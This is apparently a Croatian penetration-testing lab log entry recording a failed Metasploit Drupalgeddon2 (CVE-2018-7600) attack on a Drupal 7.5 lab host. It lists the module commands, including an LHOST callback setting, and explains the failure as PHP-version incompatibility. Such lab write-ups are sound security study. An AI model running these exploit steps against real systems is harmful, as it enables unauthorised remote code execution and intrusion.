# E12 - Drupalgeddon2 (negativan rezultat - inkompatibilnost modula)

**Cilj:** iskoristiti poznatu Drupalgeddon2 ranjivost (CVE-2018-7600 / SA-CORE-2018-002) na Drupal 7.5 instalaciji dostupnoj na 10.10.10.100/drupal, otkrivenoj ručnom provjerom web servera (Apache na portu 80) i CHANGELOG.txt datoteke.

**Preduvjeti:** Drupal 7.5 (2011) dostupan na /drupal, verzija potvrđena kao ranjiva automatskom provjerom modula.

**Alat:** Metasploit Framework (exploit/unix/webapp/drupal_drupalgeddon2).

**Postupak:**

    use exploit/unix/webapp/drupal_drupalgeddon2
    set RHOSTS 10.10.10.100
    set TARGETURI /drupal
    set LHOST 10.10.10.10
    run

Nakon prvog neuspjeha, uključen je DUMP_OUTPUT radi dijagnostike:

    set DUMP_OUTPUT true
    run

Isto je ponovljeno s eksplicitno postavljenim target tipom (Unix In-Memory):

    set TARGET 7
    run

**Ishod:** automatska provjera modula dosljedno potvrđuje da je verzija Drupala ranjiva ("The target appears to be vulnerable"), no exploit nikad ne uspijeva otvoriti sesiju. DUMP_OUTPUT otkriva pravi uzrok: PHP notice greška ("Undefined index: #value" i "#suffix" u file_ajax_upload() funkciji) koja se dosljedno ponavlja kroz sve pokušaje (4 pokušaja, 2 različita target tipa) - modul koristi AJAX file-upload trik za injektiranje payload koda koji očekuje specifičan format PHP array odgovora, a instalirana PHP verzija na cilju (vjerojatno PHP 7.x) rukuje praznim/nedostajućim array ključevima drugačije nego PHP verzija za koju je modul izvorno pisan (uobičajeno PHP 5.x okruženje). Modul čak eksplicitno upozorava na zaostale privremene datoteke na targetu (/tmp/*.php) koje nisu iskorištene jer payload nikad nije izvršen.

**Dokazi:** evidence/E12/capture.pcap

**Ograničenja:** ovo je dosljedan, reproducibilan negativan rezultat uzrokovan razlikom u verziji okoline (PHP), ne odsustvom same ranjivosti - Drupal 7.5 instalacija je stvarno ranjiva na Drupalgeddon2, ali automatizirani exploit modul ne uspijeva zbog kompatibilnosti s instaliranim PHP interpreterom. Ovo je treći različit uzrok neuspjeha kroz projekt (E05: ranjivost fizički odsutna unatoč bannera; E06: specifična konfiguracija odsutna; E12: inkompatibilnost exploit tooling-a s okolinom) - zajedno čine zaokruženu sliku zašto "ranjiva verzija" prema banneru/scanneru ne znači uvijek uspješnu eksploataciju, i obrnuto, zašto bi ručna ili prilagođena eksploatacija (izvan gotovog Metasploit modula) mogla uspjeti gdje automatizirani alat ne uspijeva.
